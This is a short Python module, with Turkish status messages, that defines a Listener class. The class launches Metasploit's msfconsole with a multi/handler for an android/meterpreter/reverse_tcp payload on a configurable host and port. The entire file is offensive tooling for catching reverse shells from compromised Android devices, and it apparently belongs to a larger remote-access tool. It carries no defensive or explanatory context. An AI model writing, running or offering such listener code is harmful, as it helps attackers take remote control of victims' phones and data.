import subprocess

class Listener:
    def __init__(self, config):
        self.config = config
    
    def start(self):
        print("[+] Listener başlatılıyor...")
        try:
            subprocess.run([
                'msfconsole',
                '-q',
                '-x',
                f'use exploit/multi/handler; set payload android/meterpreter/reverse_tcp; set LHOST {self.config.get("LHOST", "0.0.0.0")}; set LPORT {self.config.get("LPORT", "4444")}; exploit'
            ])
        except Exception as e:
            print(f"[!] Hata: {e}")
